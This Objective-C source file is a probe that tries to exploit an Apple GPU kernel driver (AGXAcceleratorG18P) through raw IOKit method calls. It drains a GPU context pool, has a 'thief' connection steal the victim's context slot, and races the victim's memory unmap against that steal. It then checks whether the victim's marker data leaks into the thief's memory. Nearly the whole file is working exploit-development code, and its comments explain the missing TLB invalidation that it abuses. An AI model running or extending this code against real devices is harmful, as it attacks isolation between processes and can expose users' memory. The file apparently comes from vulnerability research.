// unmap_race — Path B direction (3): race victim unmap against the steal.
//
// Mechanism (offline-proven, Session 15):
//   ep11 REMOVE_CTX_ID and ep10 SET_CTX_ID issue ZERO GMMU TLB invalidation.
//   ep9 UNMAP_CONTINUE is the only ctx-adjacent endpoint that flushes GMMU,
//   and it flushes BY PHYSICAL PAGE (no ASID). So if the victim's pages are
//   unmapped AFTER the thief has installed its own root_pa into the stolen
//   ctx slot, the by-PA flush targets the victim's OLD physical pages while
//   the stale GMMU entries tagged with that ctx may still be live.
//
// This probe does NOT need clean GPU execution (proven impossible for Metal
// AGXCL replay). It only needs:
//   - the steal to happen (pool_alloc runs in prepare, before GPU execution)
//   - sel 9 (destroy resource -> unmap) on the victim AFTER the steal
//   - no panic, device stays 24A437
//
// Variants (each a fresh process run, selected by argv/env or compile flag):
//   A: baseline    — victim unmap BEFORE any steal (control)
//   B: post-steal  — victim unmap AFTER the 64th connection steals
//   C: concurrent  — victim unmap racing the thief's submit on another thread
//
// Hard constraints honoured:
//   - pure userspace, NO KRW
//   - never resubmit a victim GART whose m_contextID == -1
//   - background queue + _exit(0), no main-thread block (20s launch watchdog)

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <stdlib.h>
#include <time.h>
#include <sys/time.h>
#include <mach/mach.h>
#include <mach/vm_region.h>
#include <pthread.h>

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

static double nowSec(void) {
    struct timeval tv; gettimeofday(&tv, NULL);
    return (double)tv.tv_sec + (double)tv.tv_usec / 1e6;
}

static uint64_t rwRegionLen(const void* p) {
    uint64_t cur = (uint64_t)p, total = 0;
    for (int i = 0; i < 64; i++) {
        vm_address_t a = cur; vm_size_t sz = 0;
        vm_region_basic_info_data_64_t info; mach_msg_type_number_t c = VM_REGION_BASIC_INFO_COUNT_64; mach_port_t port;
        if (vm_region_64(mach_task_self(), &a, &sz, VM_REGION_BASIC_INFO_64, (vm_region_info_t)&info, &c, &port) != KERN_SUCCESS) break;
        if (a != cur || !(info.protection & VM_PROT_READ) || !(info.protection & VM_PROT_WRITE)) break;
        total += sz; cur += sz;
    }
    return total;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
    uint64_t ownVA, ownCPU;
    uint32_t ownRid;
    uint64_t ownSize;
};

static int openRaw(io_service_t svc, RawConn* rc, uint64_t ownSize) {
    memset(rc, 0, sizeof(*rc));
    rc->ownSize = ownSize;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &rc->c);
    if (kr != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    uint8_t rIn[0x68] = {0};
    const uint8_t baseBytes[] = {0x00,0,0,0,0,0,0,0, 1,0,1,0,1,0,0,0, 1,1,0,1,0x30,0x04};
    memcpy(rIn, baseBytes, sizeof(baseBytes));
    *(uint64_t*)(rIn + 0x38) = ownSize; *(uint64_t*)(rIn + 0x40) = ownSize; *(uint64_t*)(rIn + 0x48) = ownSize;
    uint8_t rOut[0x200] = {0}; size_t rOutSz = 0x200;
    kern_return_t kr8 = IOConnectCallMethod(rc->c, 8, NULL, 0, rIn, 0x68, NULL, NULL, rOut, &rOutSz);
    if (kr8 != KERN_SUCCESS) return -2;
    rc->ownVA = *(uint64_t*)rOut; rc->ownCPU = *(uint64_t*)(rOut + 0x08);
    rc->ownRid = *(uint32_t*)(rOut + 0x24);
    return 0;
}

// sel 9: destroy resource -> drives unmap (ep8/ep9). Does NOT resubmit the GART.
static kern_return_t delResource(io_connect_t c, uint32_t rid) {
    uint64_t din[1] = { rid };
    return IOConnectCallMethod(c, 9, din, 1, NULL, 0, NULL, NULL, NULL, NULL);
}

static uint64_t submitCompA(RawConn* rc, const uint8_t* compA) {
    memset((void*)rc->vaA, 0, 0x4000);
    memset((void*)rc->vaB, 0, 0x1000);
    memcpy((void*)rc->vaA, compA, 0x404);
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8) = 1; *(uint32_t*)(b + 12) = 0x80000000;
    *(uint32_t*)(b + 0x18) = 0xac; *(uint32_t*)(b + 0x1c) = 0x404;
    *(uint32_t*)(b + 0x20) = 0; *(uint32_t*)(b + 0x2c) = 0;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}

// ---- shared state for the concurrent variant ----
static RawConn gVictim;
static const uint8_t* gCompA = NULL;
static io_service_t gSvc = 0;
static volatile int gThiefGo = 0;
static volatile double gThiefSubmitT = 0;
static volatile uint64_t gThiefStatus = 0;
static volatile int gThiefDone = 0;
static RawConn gThief;

static void* thiefThread(void* arg) {
    while (!gThiefGo) { usleep(200); }
    int tr = openRaw(gSvc, &gThief, 0x100000);
    logline("THREAD thief open=%d conn=%#x t=%.6f\n", tr, gThief.c, nowSec());
    if (tr != 0) { gThiefDone = 1; return NULL; }
    gThiefSubmitT = nowSec();
    gThiefStatus = submitCompA(&gThief, gCompA);
    logline("THREAD thief submit status=%llu t=%.6f\n", (unsigned long long)gThiefStatus, nowSec());
    gThiefDone = 1;
    return NULL;
}

// Mode is baked in at compile time via -DUNMAP_MODE_CHAR='X' so the same
// source can be built into three separate probe dirs without launch argv.
#ifndef UNMAP_MODE_CHAR
#define UNMAP_MODE_CHAR 'B'
#endif

static void runVariant(char mode) {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString* name = [NSString stringWithFormat:@"unmap_race_%c.log", mode];
    lf = fopen([[docs stringByAppendingPathComponent:name] UTF8String], "w");
    NSBundle* mb = [NSBundle mainBundle];
    NSData* dA = [NSData dataWithContentsOfFile:[mb pathForResource:@"compA" ofType:@"bin"]];
    gCompA = (const uint8_t*)dA.bytes;
    logline("UNMAP_RACE mode=%c begin wall=%.6f compA_len=%lu\n", mode, nowSec(), (unsigned long)dA.length);

    gSvc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));

    // Victim: 1MB resource, marker at +0x1000, submit once to take ctx 1.
    uint64_t victimSize = 0x100000;
    int vr = openRaw(gSvc, &gVictim, victimSize);
    logline("VICTIM open=%d conn=%#x qid=%llu ownVA=%#llx ownCPU=%#llx ownRid=%u\n",
            vr, gVictim.c, (unsigned long long)gVictim.qid,
            (unsigned long long)gVictim.ownVA, (unsigned long long)gVictim.ownCPU, gVictim.ownRid);
    if (vr != 0) { logline("VICTIM open failed, abort\n"); fclose(lf); _exit(1); }

    uint64_t cpuMapped = rwRegionLen((void*)gVictim.ownCPU);
    logline("VICTIM cpuMapped=%llu\n", (unsigned long long)cpuMapped);
    uint64_t markerOff = 0x1000;
    uint32_t* vp = (uint32_t*)(gVictim.ownCPU + markerOff);
    if (markerOff + 256 <= cpuMapped) {
        for (int i = 0; i < 64; i++) vp[i] = 0xCAFE0000 | i;
        logline("VICTIM marker: %08x %08x %08x %08x\n", vp[0], vp[1], vp[2], vp[3]);
    }
    uint64_t vs = submitCompA(&gVictim, gCompA);
    logline("VICTIM submit status=%llu t=%.6f\n", (unsigned long long)vs, nowSec());
    usleep(200 * 1000);

    // ---- mode A: control, unmap BEFORE any steal ----
    if (mode == 'A') {
        double t0 = nowSec();
        kern_return_t kr9 = delResource(gVictim.c, gVictim.ownRid);
        logline("A unmap(pre-steal) kr=%#x dt=%.3fms t=%.6f\n", kr9, (nowSec()-t0)*1000, nowSec());
        usleep(300 * 1000);
        logline("A control done (no steal performed)\n");
        fclose(lf); lf = NULL; _exit(0);
    }

    // Fill 62 more connections (idx 1..62) -> 63 total exhaust free_stack.
    static RawConn conns[64];
    conns[0] = gVictim;
    for (int i = 1; i < 63; i++) {
        int r = openRaw(gSvc, &conns[i], 0x10000);
        if (r != 0) { logline("conn %d open fail %d\n", i, r); break; }
        uint64_t s = submitCompA(&conns[i], gCompA);
        if (i % 16 == 0 || i == 62) logline("conn %d status=%llu t=%.6f\n", i, (unsigned long long)s, nowSec());
        usleep(70 * 1000);
    }
    logline("POOL_DRAINED 63 conns t=%.6f\n", nowSec());
    usleep(400 * 1000);

    // ---- mode B: unmap strictly AFTER the steal ----
    if (mode == 'B') {
        RawConn thief;
        int tr = openRaw(gSvc, &thief, 0x100000);
        logline("B thief open=%d conn=%#x ownVA=%#llx ownRid=%u\n", tr, thief.c,
                (unsigned long long)thief.ownVA, thief.ownRid);
        if (tr != 0) { logline("B thief open failed\n"); fclose(lf); _exit(1); }
        double ts = nowSec();
        uint64_t tst = submitCompA(&thief, gCompA);
        logline("B thief submit status=%llu t=%.6f (STEAL)\n", (unsigned long long)tst, nowSec());
        usleep(400 * 1000);  // let steal + restart settle

        double t0 = nowSec();
        kern_return_t kr9 = delResource(gVictim.c, gVictim.ownRid);
        logline("B unmap(post-steal) kr=%#x dt=%.3fms t=%.6f\n", kr9, (nowSec()-t0)*1000, nowSec());
        usleep(400 * 1000);

        // After unmap, allocate a fresh same-size resource on the THIEF and check
        // whether the victim's old marker shows up (physical page reuse judge).
        uint64_t thiefMapped = rwRegionLen((void*)thief.ownCPU);
        logline("B thief cpuMapped=%llu\n", (unsigned long long)thiefMapped);
        if (markerOff + 256 <= thiefMapped) {
            uint32_t* tp = (uint32_t*)(thief.ownCPU + markerOff);
            logline("B thief read: %08x %08x %08x %08x\n", tp[0], tp[1], tp[2], tp[3]);
            int hit = 0;
            for (int i = 0; i < 64; i++) if (tp[i] == (0xCAFE0000u | i)) hit++;
            logline("B PHYS_JUDGE hits=%d/64 (nonzero => victim page reached thief)\n", hit);
        }
        logline("B done\n");
        fclose(lf); lf = NULL; _exit(0);
    }

    // ---- mode C: unmap racing the thief submit ----
    if (mode == 'C') {
        pthread_t th;
        pthread_create(&th, NULL, thiefThread, NULL);
        usleep(50 * 1000);          // let thief thread open its connection
        gThiefGo = 1;               // release thief submit
        // Immediately race the victim unmap against the thief's pool_alloc.
        double t0 = nowSec();
        kern_return_t kr9 = delResource(gVictim.c, gVictim.ownRid);
        double t1 = nowSec();
        logline("C unmap(race) kr=%#x t_start=%.6f t_end=%.6f dt=%.3fms\n", kr9, t0, t1, (t1-t0)*1000);
        // Wait for thief to finish (bounded).
        for (int i = 0; i < 200 && !gThiefDone; i++) usleep(10 * 1000);
        logline("C thiefDone=%d thiefStatus=%llu thiefSubmitT=%.6f\n",
                gThiefDone, (unsigned long long)gThiefStatus, gThiefSubmitT);
        if (gThiefSubmitT > 0) {
            logline("C ORDER: unmap_start - thief_submit = %+.3fms (negative => unmap first)\n",
                    (t0 - gThiefSubmitT) * 1000);
        }
        pthread_join(th, NULL);
        usleep(400 * 1000);
        if (gThiefDone && gThief.ownCPU) {
            uint64_t tm = rwRegionLen((void*)gThief.ownCPU);
            if (markerOff + 256 <= tm) {
                uint32_t* tp = (uint32_t*)(gThief.ownCPU + markerOff);
                logline("C thief read: %08x %08x %08x %08x\n", tp[0], tp[1], tp[2], tp[3]);
                int hit = 0;
                for (int i = 0; i < 64; i++) if (tp[i] == (0xCAFE0000u | i)) hit++;
                logline("C PHYS_JUDGE hits=%d/64\n", hit);
            }
        }
        logline("C done\n");
        fclose(lf); lf = NULL; _exit(0);
    }

    logline("unknown mode %c\n", mode);
    fclose(lf); lf = NULL; _exit(1);
}

int main(int argc, char** argv) {
    @autoreleasepool {
        char mode = UNMAP_MODE_CHAR;
        const char* env = getenv("UNMAP_MODE");
        if (env && env[0]) mode = env[0];
        if (argc > 1 && argv[1][0]) mode = argv[1][0];
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            runVariant(mode);
        });
        CFRunLoopRun();
        return 0;
    }
}